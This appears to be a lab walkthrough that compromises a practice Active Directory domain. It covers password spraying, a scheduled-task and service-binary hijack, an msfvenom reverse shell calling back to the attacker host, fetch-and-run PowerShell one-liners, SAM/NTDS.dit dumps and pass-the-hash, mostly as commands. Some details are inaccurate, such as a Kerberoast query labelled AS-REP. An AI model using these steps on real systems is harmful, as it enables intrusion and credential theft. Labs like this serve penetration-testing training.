# Chain 11: Cold Storage

> Escalate through a task, comb the host for credentials, and crack any encryption in your way.

**Tags:** Password Spraying, Scheduled Task Abuse, Service Binary Hijack, Encrypted Archive Cracking (zip2john), BloodHound, LSA / SAM Dump, Shadow Copy (diskshadow), NTDS.dit Extraction, Pass-the-Hash

**Domain:** `hackerblueprint.local` · **Machines:** DC01 (`10.0.2.9`), CLIENT-1, CLIENT-2
**Starting credential:** `j.miller : Marines#1`

> [!note] Setup
> Make sure you've completed the steps in **AD Chain 11 – Setup & Downloads** before starting. The DC is static at `10.0.2.9`; the two clients use DHCP, so their IPs are written `<CLIENT-1>` and `<CLIENT-2>` throughout. Replace `<kali-ip>` with your own lab address.

---

## Attack Flow (overview)

- **Step 0.** Host discovery, nmap, and BloodHound setup.
- **Step 1.** AD enumeration — no AS-REP, no Kerberoast. Build user and password lists.
- **Step 2.** Password spray across SMB / WMI / WinRM / RDP. `j.miller` is the only hit; RDP works on CLIENT-1 (port 13389).
- **Step 3.** RDP into CLIENT-1 as `j.miller`. Run PowerUp and PrivescCheck — no direct privesc. Walk the filesystem: `C:\IT\` holds handover notes and legacy VPN creds (dead end). Spider shares, check ADCS (no CA) and WES (no exploit).
- **Step 4.** Scheduled task `BackupSvcWeb` runs `decoy-web.ps1` as SYSTEM. Users group has Modify on the script. Overwrite it, reboot → `j.miller` is local admin on CLIENT-1.
- **Step 5.** Dump SAM/LSA on CLIENT-1. Hunt profiles — `svc_backup` has `backup.zip`. Exfiltrate via SMB server, crack with `zip2john` → `a.reed : Raiders#1`.
- **Step 6.** Spray `a.reed` → WinRM admin on CLIENT-2.
- **Step 7.** `Deploy-Agent.ps1` on admin desktop is unreadable. PowerUp finds writable service binary `PrintConfigSvc`. Replace binary, reboot → SYSTEM on CLIENT-2. Read `Deploy-Agent.ps1` → `t.okoro : Macj*2216`.
- **Step 8.** `t.okoro` is admin on DC01. Shadow copy + `robocopy /b` NTDS.dit. Offline `secretsdump` → Administrator NTLM hash. Pass-the-hash → SYSTEM on DC01. **Domain compromised.**

---

## Attack Chain

### Step 0: Host Discovery and BloodHound Setup

*Timestamp: 0:00*

The lab provides one credential in a file. Sweep the subnet, build a target list, and start a full port scan.

**Kali**
```
cd AD_CHAIN_11
cat starting_credentials.txt
```

The file holds `j.miller : Marines#1`.

```
ip a
```

Note your lab interface address — it becomes the callback and file server for later steps.

```
netexec smb 10.0.2.0/24
```

Three hosts answer: DC01 (`10.0.2.9`) and two clients. All are in `hackerblueprint.local`.

Create a target file with the three IPs, one per line:

```
gedit ips
```

**ips**
```
10.0.2.9
10.0.2.132
10.0.2.133
```

Start the full TCP scan in one terminal tab (it runs while you set up BloodHound in another):

```
nmap -v -p- -sV -sC -Pn -iL ips -oN nmap.log
```

Scans all 65 535 ports on the three hosts with version and default script probes.

> [!tip]
> Start the port scan first and set up BloodHound second. Two parallel nmap scans only slow each other down.

*Timestamp: 1:48*

Download the BloodHound CE compose file and start it. If containers from a previous chain hold ports 7474 or 8080, clean them up first.

```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker-compose pull && docker-compose up -d
```

If the first start fails with a port conflict:

```
ss -lntu
docker-compose down -v
docker rm -f $(docker ps -aq); docker volume prune -f
docker volume rm ad_chain_10_neo4j-data ad_chain_10_postgres-data
docker-compose pull && docker-compose up -d
```

Read the generated admin password:

```
docker-compose logs bloodhound | grep -i passw
```

*Timestamp: 5:00*

Collect the domain graph as `j.miller` and upload it.

```
netexec ldap 10.0.2.9 -u j.miller -p 'Marines#1' --bloodhound --collection All --dns-server 10.0.2.9
cp /root/.nxc/logs/*_bloodhound.zip /tmp
```

Open `http://localhost:8080`, sign in as admin, and upload the zip from `/tmp`.

> [!tip]
> Wait for the import to finish (the upload dialog closes and the database panel updates). Uploading the same zip twice is harmless — duplicates resolve when the import job completes.

---

### Step 1: AD Enumeration and User List

*Timestamp: 12:12*

Check for AS-REP roastable and Kerberoastable accounts in the BloodHound Explore tab:

**BloodHound Cypher (AS-REP)**
```
MATCH (u:User) WHERE u.hasspn=true AND u.enabled = true AND NOT u.objectid ENDS WITH '-502' AND NOT COALESCE(u.gmsa, false) = true AND NOT COALESCE(u.msa, false) = true RETURN u LIMIT 100
```

No rows — pre-authentication is enabled on every user. Kerberoasting also returns nothing. Passwords are the way in.

Build the user list from the domain controller:

**Kali**
```
netexec smb 10.0.2.9 -u j.miller -p 'Marines#1' --users | fgrep -v '[' | fgrep -vi '-Username-' | awk '{print $5}' | tee users
```

Saves one username per line to `users`. Run the unfiltered version too so you can read the description column:

```
netexec smb 10.0.2.9 -u j.miller -p 'Marines#1' --users
```

> [!tip]
> Read the descriptions, not just the names. An account described as a backup or legacy service account is the one most likely to share a password with a machine.

---

### Step 2: Password Spray Across All Protocols

*Timestamp: 16:48*

Create the password file and add the starting password:

**Kali**
```
gedit pass
```

Spray every user against every host, over every protocol:

```
netexec smb ips -u users -p pass --continue-on-success
netexec smb ips -u users -p pass --continue-on-success | grep -vi STATUS_LOGON_FAILURE
```

Only `j.miller` hits — the starting credential is not reused by any other account.

Narrow to `j.miller` and check each protocol:

```
netexec smb ips -u j.miller -p pass --continue-on-success
netexec wmi ips -u j.miller -p pass --continue-on-success
netexec winrm ips -u j.miller -p pass --continue-on-success
netexec rdp ips -u j.miller -p pass --continue-on-success
```

WinRM refuses all three hosts. RDP accepts the DC and CLIENT-2 on port 3389, but CLIENT-1 is missing — the nmap scan showed it listens on a non-standard port.

```
netexec rdp --help
netexec rdp ips -u j.miller -p pass --port 13389
```

CLIENT-1 answers with `Pwn3d!` on port 13389. The first client runs RDP on a high port.

> [!tip]
> Always add a port check for RDP and WinRM. A host that is silent on 3389 may answer on a high port, and nmap already told you which.

---

### Step 3: RDP to CLIENT-1

*Timestamp: 20:10*

Connect to `<CLIENT-1>` on port 13389 as `j.miller` and accept the certificate warning.

**CLIENT-1 (RDP)**
```
whoami /all
```

No administrative group, no abusable privilege — the token has only what every interactive user gets. Escalation must come from the host, not the directory.

> [!tip]
> Run `whoami /all` in every new session. It is the fastest way to see whether the account already has an administrative group or a privilege like SeImpersonate.

---

### Step 4: Local Enumeration on CLIENT-1

*Timestamp: 23:12*

Serve tools from Kali and run the privilege escalation checkers.

**Kali**
```
cd /opt/tools/privesc
ls
python3 -m http.server 80
```

**CLIENT-1 (PowerShell)**
```
cd c:\windows\tasks
wget 10.0.2.135/PowerUp.ps1|iex;Invoke-AllChecks
```

PowerUp reports a hijackable path under the user's AppData — a classic false positive on current Windows.

```
wget 10.0.2.135/PrivescCheck.ps1|iex;Invoke-PrivescCheck > priv.log
```

Saves the full report to `priv.log` for later searching.

```
netstat -ano | findstr /i listening
```

Shows locally bound ports including the web service and the high RDP port.

> [!tip]
> The hijackable AppData path and the wlbsctrl.dll hint are false positives on current Windows. Focus on service binaries and scheduled tasks instead.

*Timestamp: 29:20*

Walk the filesystem by hand.

```
tree c:\users
tree /a /f c:\users
```

A fourth profile exists: `svc_backup`. No ordinary user account should have a profile on a workstation.

```
cd c:\
ls
ls -force
```

Two non-default folders at the root: `inetpub` and `IT`.

```
cd .\inetpub\
ls
```

Empty web root — not the way in.

```
ls -force .\Recovery\
ls -force .\Recovery\OEM\
```

Access denied on Recovery — expected for a standard user.

```
ls -force .\IT\
```

Three text files with recent dates. Read them all:

```
cat .\IT\handover.txt
```

Names a reporting portal and a retired file server.

```
cat .\IT\hosts_backup.txt
```

Host inventory listing the controller and an old file server, explaining the shares moved to this client.

```
cat .\IT\old_vpn_creds.txt
```

A legacy VPN credential. The password is added to the spray file even though it may be dead.

> [!tip]
> Read every note twice: once for credentials, once for the network picture. This inventory named the real hosts before the scan finished.

*Timestamp: 32:24*

Test the VPN password everywhere.

**Kali**
```
netexec rdp ips -u j.miller -p pass --port 13389
netexec rdp ips -u j.miller -p pass --continue-on-success
netexec rdp ips -u users -p pass --continue-on-success
netexec smb ips -u users -p pass --continue-on-success
```

Nothing new — the legacy account was removed from the directory and the password is not reused.

Check local accounts on the client:

**CLIENT-1 (PowerShell)**
```
net user
net user /domain
```

A local account `Sophia` exists. Test it:

**Kali**
```
netexec smb ips -u Sophia -p pass --local-auth
netexec smb ips -u Sophia -p 'Password112233!' --local-auth
```

`Sophia` is a local administrator on CLIENT-1 (`Pwn3d!`), but this doesn't add reach — we're already on this host.

> [!tip]
> `--local-auth` sends the logon to the host's SAM instead of the domain. A hit is only useful if that local admin adds reach you don't already have.

*Timestamp: 35:44*

Spider the shares and check ADCS and kernel exploits.

**Kali**
```
netexec smb ips -u j.miller -p pass --shares -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=.
cat 10.0.2.132.json
cat 10.0.2.9.json
```

The controller's readable shares are only the two stock policy shares. The client gives back the same three IT text files — nothing new.

Check for a certificate authority:

```
certipy-ad find -u j.miller@hackerblueprint.local -p 'Marines#1' -dc-ip 10.0.2.9 -vulnerable -stdout
certipy-ad find -u j.miller@hackerblueprint.local -p 'Marines#1' -dc-ip 10.0.2.9 -vulnerable -stdout -debug
certipy-ad find -u j.miller@hackerblueprint.local -p 'Marines#1' -dc-ip 10.0.2.133 -vulnerable -stdout
```

TLS handshake resets on every host — no certificate authority is installed. The ADCS path is closed.

Check for kernel exploits:

**CLIENT-1 (PowerShell)**
```
systeminfo
systeminfo | clip
```

**Kali**
```
git clone https://github.com/bitsadmin/wesng.git
cd wesng
gedit systeminfo.txt
python3 wes.py --update-wes
python3 wes.py systeminfo.txt
python3 wes.py systeminfo.txt -e -s critical
```

The unfiltered run shows 2398 candidates, but filtering to critical with a public exploit leaves a single candidate, and no working exploit is available. The kernel path is closed.

> [!tip]
> certipy failing with a connection reset is the normal answer on a domain without a CA. Note it and move to the next technique.

---

### Step 5: Scheduled Task Hijack → Local Admin on CLIENT-1

*Timestamp: 45:40*

Look for non-Microsoft scheduled tasks. The PowerShell one-liner fails when run from PowerShell because `$_` is expanded by the outer shell — run it from cmd instead.

**CLIENT-1 (cmd)**
```
powershell -c "Get-ScheduledTask | where {$_.TaskPath -notlike '\Microsoft*'} | Format-Table TaskName,TaskPath,State"
```

One non-Microsoft task: `BackupSvcWeb`, in the Running state.

```
schtasks /query /tn "backupsvcweb" /V /FO LIST
```

Three key facts: it runs as **SYSTEM**, it triggers **At System Start**, and it runs `C:\ProgramData\BackupSvc\decoy-web.ps1`.

**CLIENT-1 (PowerShell)**
```
cat C:\\ProgramData\\BackupSvc\\decoy-web.ps1
```

A small HTTP listener serving a static page — a decoy that makes the folder look like a real service.

Check the permissions:

```
get-acl C:\\ProgramData\\BackupSvc\\decoy-web.ps1 | fl
icacls C:\\ProgramData\\BackupSvc\\decoy-web.ps1
```

The Users group has **(M)** — Modify rights. Any user can replace the script content.

Prove the write:

```
echo 'test' > C:\\ProgramData\\BackupSvc\\decoy-web.ps1
cat C:\\ProgramData\\BackupSvc\\decoy-web.ps1
```

The file now holds only the word `test`. Write the real payload:

```
echo 'net localgroup administrators j.miller /add' > C:\ProgramData\BackupSvc\decoy-web.ps1
cat C:\ProgramData\BackupSvc\decoy-web.ps1
```

Confirm the baseline before rebooting:

```
whoami
whoami /all
```

No admin group yet. Reboot to trigger the task:

```
Restart-Computer
```

The task fires at system start and runs the payload as SYSTEM, adding `j.miller` to local Administrators.

> [!tip]
> The PowerShell `$_` failure is worth remembering: inside double quotes the outer shell expands the dollar variable before the inner command sees it. Type it in cmd, or use single quotes around the whole argument.

---

### Step 6: Credential Harvest on CLIENT-1

*Timestamp: 51:12*

Confirm the escalation after reboot.

**Kali**
```
netexec smb ips -u j.miller -p pass
```

CLIENT-1 now reports `(Pwn3d!)`. The other two hosts accept the password without admin — the group change was local.

Dump secrets:

```
netexec smb ips -u j.miller -p pass --sam
netexec smb ips -u j.miller -p pass --lsa
impacket-secretsdump j.miller:'Marines#1'@<CLIENT-1>
```

The SAM gives local account hashes. The LSA gives cached domain logons and machine account keys. None of these are a domain admin hash — local admin on one machine is a step, not the end.

> [!tip]
> A local administrator is not a domain administrator. Write down exactly which host the `Pwn3d!` line names, and keep hunting for a domain path.

*Timestamp: 55:00*

Hunt profiles and PowerShell history now that the full profile tree is readable.

**CLIENT-1 (PowerShell)**
```
tree /a /f c:\users
```

`backup.zip` sits in `C:\Users\svc_backup\Documents\`.

Check PowerShell history files:

```
Get-PSReadLineOption | fl HistorySavePath
cat C:\Users\j.miller\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat C:\Users\svc_backup\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat C:\Users\sophia\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Own history holds only our commands. `svc_backup` has no history file (never ran interactive PowerShell). `sophia` has an empty one. No password leak from history — the archive is the lead.

> [!tip]
> History files are worth checking on every host. They often contain a command with a password in it. An empty result is also a finding — note it.

*Timestamp: 57:12*

Exfiltrate the archive via an SMB server and crack it.

```
cd C:\users\svc_backup\Documents\
ls
```

A single file: `backup.zip`, ~1 KB and encrypted.

**Kali**
```
impacket-smbserver share . -debug -smb2support
```

**CLIENT-1 (PowerShell)**
```
net use \\<kali-ip>\share
copy .\backup.zip \\<kali-ip>\share
```

The archive lands on Kali. Standard `unzip` cannot handle AES encryption:

**Kali**
```
unzip backup.zip
```

Every entry is reported as unreadable. Use 7-Zip and crack the password:

```
zip2john backup.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

**Archive password:** `bLo0dY_h3Ll`

Extract with the cracked password:

```
7z e backup.zip -p'bLo0dY_h3Ll'
```

Three files inside:

```
cat invoice.pdf
```

A paid invoice — decoy, no hidden text.

```
cat notes.txt
```

Names the finance box and the backup schedule.

```
cat a_reed_creds.txt
```

**Result:** `a.reed : Raiders#1` — the finance account credential. The note mentions RDP was moved off the default port on this host.

Add `Raiders#1` to the password file.

> [!tip]
> Mount your own share instead of downloading: outbound SMB from the target is allowed far more often than inbound. Start the server in the folder you want the file to land in.

---

### Step 7: a.reed → CLIENT-2

*Timestamp: 1:05:20*

Spray the updated password list.

**Kali**
```
netexec smb ips -u users -p pass --continue-on-success
netexec smb ips -u a.reed -p pass --continue-on-success
netexec smb ips -u a.reed -p 'Raiders#1' --continue-on-success
```

`a.reed` is accepted on all three hosts (normal for a domain account).

```
netexec winrm ips -u a.reed -p 'Raiders#1' --continue-on-success
netexec wmi ips -u a.reed -p 'Raiders#1'
netexec rdp ips -u a.reed -p 'Raiders#1'
```

WinRM gives an administrative result on CLIENT-2 only. Connect:

```
evil-winrm -i <CLIENT-2> -u a.reed -p 'Raiders#1'
```

**CLIENT-2 (WinRM)**
```
whoami /all
```

`a.reed` is in the Remote Management Users group on this machine — a full admin session.

> [!tip]
> Spray the whole list after every new password. The account that answers is often not the one the password was found next to, because administrators reuse passwords across accounts.

---

### Step 8: Service Binary Hijack → SYSTEM on CLIENT-2

*Timestamp: 1:13:12*

Check for leads on CLIENT-2.

**CLIENT-2 (PowerShell)**
```
tree /a /f c:\users
```

A script `Deploy-Agent.ps1` sits on the Administrator desktop. Try to read it:

```
cd C:\Users\Administrator\Desktop\
cat .\Deploy-Agent.ps1
get-acl .\Deploy-Agent.ps1 | fl
```

Both return access denied — this file is locked down. Fall back to automated checks:

```
cd ..\..\
wget <kali-ip>/PowerUp.ps1|iex;Invoke-AllChecks
```

PowerUp reports one service whose binary any authenticated user can modify: `PrintConfigSvc`.

```
sc.exe qc PrintConfigSvc
```

Three key facts: it runs as **LocalSystem**, it starts **Auto**, and its binary is `C:\Apps\PrintConfig\printconfig.exe`.

```
get-acl C:\Apps\PrintConfig\printconfig.exe | fl
```

The Users group has Modify rights on the binary.

Can the service be restarted?

```
sc.exe start PrintConfigSvc
sc.exe stop PrintConfigSvc
```

Both denied. Check the security descriptor:

```
(sc.exe sdshow PrintConfigSvc|ConvertFrom-SddlString).DiscretionaryAcl
```

The interactive user has only limited rights — no start or stop. The service starts with the machine, so replacing the binary and rebooting is enough.

Prove the write:

```
echo a > C:\Apps\PrintConfig\printconfig.exe
cat C:\Apps\PrintConfig\printconfig.exe
```

The binary now holds a single letter — the Modify right is confirmed.

> [!tip]
> Read the service descriptor before planning the attack. Write access to the binary plus an automatic start is enough — start or stop rights are not needed.

*Timestamp: 1:19:08*

Build the reverse shell payload and replace the service binary.

**Kali**
```
cd /opt/tools/privesc
msfvenom -p windows/x64/shell_reverse_tcp -a x64 --platform windows LHOST=eth0 LPORT=443 -f exe > shell.exe
```

Rename `shell.exe` to `printconfig.exe` so the web server serves it under the right name, then ensure the HTTP server is running:

```
mv shell.exe printconfig.exe
python3 -m http.server 80
```

Start a listener:

```
rlwrap nc -lvnp 443
```

Download the payload onto CLIENT-2, overwriting the service binary:

**CLIENT-2 (PowerShell)**
```
wget <kali-ip>/printconfig.exe -o C:\Apps\PrintConfig\printconfig.exe
```

Test the payload with a manual run:

```
C:\Apps\PrintConfig\printconfig.exe
```

The listener catches a shell as `a.reed` (we started it, not the service). Confirm the service config is unchanged:

```
sc.exe qc PrintConfigSvc
```

Still shows Auto Start and LocalSystem. Reboot CLIENT-2 (from the RDP or WinRM session). The service starts the replaced binary as SYSTEM.

**CLIENT-2 (SYSTEM shell)**
```
whoami
```

`nt authority\system` — the escalation is confirmed.

Add `a.reed` to local Administrators so access survives without the payload:

```
net localgroup administrators a.reed /add
```

**Kali**
```
netexec smb ips -u a.reed -p pass --continue-on-success
```

CLIENT-2 now shows `(Pwn3d!)` for `a.reed`.

Now read the script that was locked earlier:

**CLIENT-2 (SYSTEM)**
```
cd c:\users\administrator\desktop
cat Deploy-Agent.ps1
```

The script contains a hardcoded service account credential with a comment asking for it to be rotated after a migration that never happened.

**Result:** `t.okoro : Macj*2216`

> [!tip]
> Replace a service binary only after proving the write with a harmless file. If the service can't be restarted and the host can't be rebooted, the same idea works on the binary of a scheduled task or a startup program.

---

### Step 9: t.okoro → Shadow Copy and Domain Compromise

*Timestamp: 1:26:08*

Spray the new credential.

**Kali**
```
netexec smb ips -u users -p pass --continue-on-success | grep -vi STATUS_LOGON_FAILURE
netexec smb ips -u t.okoro -p 'Macj*2216'
```

`t.okoro` is accepted on all three hosts. Test the service account name from the script:

```
netexec smb ips -u deploy_svc -p 'Macj*2216'
```

Fails — the password is `t.okoro`'s personal password, not the service account's.

```
netexec winrm ips -u t.okoro -p 'Macj*2216'
netexec rdp ips -u t.okoro -p 'Macj*2216'
netexec wmi ips -u t.okoro -p 'Macj*2216'
```

WinRM gives an administrative result on DC01. The last machine falls.

```
evil-winrm -i 10.0.2.9 -u t.okoro -p 'Macj*2216'
```

Create the diskshadow script on Kali:

**Kali (viper.dsh)**
```
set context persistent nowriters
add volume c: alias viper
create
expose %viper% x:
```

Convert to Windows line endings and upload:

```
unix2dos viper.dsh
```

**DC01 (evil-winrm)**
```
cd c:\windows\tasks
upload viper.dsh
diskshadow /s viper.dsh
```

The shadow copy exposes the system volume as drive `X:`.

Save the registry hives and copy the directory database:

```
reg save hklm\system c:\windows\tasks\system
reg save hklm\sam c:\windows\tasks\sam
robocopy /b x:\windows\ntds . ntds.dit
```

`robocopy /b` reads the locked NTDS.dit through the shadow copy in backup mode.

Download all three files:

```
download sam
download system
download ntds.dit
```

Extract every domain hash offline:

**Kali**
```
impacket-secretsdump -ntds ntds.dit -system system -sam sam local
```

The output includes the Administrator NTLM hash. Pass the hash to DC01:

```
impacket-psexec administrator@10.0.2.9 -hashes :c0ced2de918b4a7c1b9f4efd225dd503
```

**DC01 (psexec)**
```
whoami
```

`nt authority\system` on the domain controller. **Domain compromised.**

> [!tip]
> A shadow copy reads the volume while the directory service runs. Delete the snapshot when done so the controller is left as found: `diskshadow`, then `delete shadows all`.

---

## Rabbit Holes

| Rabbit hole (step) | Why it fails |
|--------------------|--------------|
| AS-REP roast (1) | No users with pre-authentication disabled. |
| Kerberoast (1) | No roastable SPNs registered on any enabled account. |
| Legacy VPN credentials in `C:\IT\old_vpn_creds.txt` (4) | The account was removed from the directory and the password is not reused by any live user. |
| `Sophia` local admin on CLIENT-1 (4) | A local administrator who doesn't add reach — we are already on this host. |
| ADCS / certipy (4) | No certificate authority is installed. certipy gets a TLS connection reset on every host. |
| WES kernel exploits (4) | 2398 candidates narrow to one critical with a public exploit, but no working exploit is available. |
| PowerUp AppData path hijack (4) | A false positive on current Windows builds. |
| `wlbsctrl.dll` hint (4) | Another false positive — not exploitable. |
| `Deploy-Agent.ps1` as `a.reed` (8) | The file and its ACL are both access-denied for the finance account. Only SYSTEM or a local admin can read it. |
| `deploy_svc` service account (9) | The password in the script belongs to `t.okoro`, not to the service account. `deploy_svc` rejects it. |
| `\\CLIENT-1\` share spider (4) | Returns only the same three IT text files already found by hand. |
| `invoice.pdf` in backup.zip (6) | A paid invoice — decoy with no hidden text. |

---

## Key Techniques Used
- SMB subnet sweep and full TCP port scan for host discovery
- BloodHound CE domain collection and Cypher queries
- Multi-protocol password spraying (SMB, WMI, WinRM, RDP) with non-standard port discovery
- RDP on a non-default port (13389)
- Privilege escalation checkers (PowerUp, PrivescCheck) and manual filesystem enumeration
- Scheduled task abuse: writable script executed as SYSTEM at system start
- SAM / LSA secrets dump (`netexec --sam`, `--lsa`, `impacket-secretsdump`)
- PowerShell history file inspection
- File exfiltration via `impacket-smbserver` mounted from the target
- Encrypted ZIP cracking (`zip2john` + john)
- Service binary hijack: writable binary in an auto-start LocalSystem service
- Reverse shell payload generation (`msfvenom`)
- Shadow copy with `diskshadow` for offline NTDS.dit extraction
- Offline domain hash extraction (`impacket-secretsdump -ntds`)
- Pass-the-hash to the DC (`impacket-psexec`)

## Credentials Collected

| Account | Password / Hash | Source |
|---------|----------------|--------|
| j.miller | Marines#1 | Starting credentials |
| Sophia | Password112233! | Local admin on CLIENT-1 (doesn't add reach) |
| (VPN legacy) | (from old_vpn_creds.txt) | CLIENT-1 `C:\IT\` — account removed, password dead |
| a.reed | Raiders#1 | `a_reed_creds.txt` inside `backup.zip` (svc_backup profile) |
| t.okoro | Macj*2216 | `Deploy-Agent.ps1` on CLIENT-2 Administrator desktop |
| Administrator | `c0ced2de918b4a7c1b9f4efd225dd503` (NTLM) | Offline NTDS.dit extraction via shadow copy |
| bLo0dY_h3Ll | — | Archive password for `backup.zip` (cracked with zip2john) |
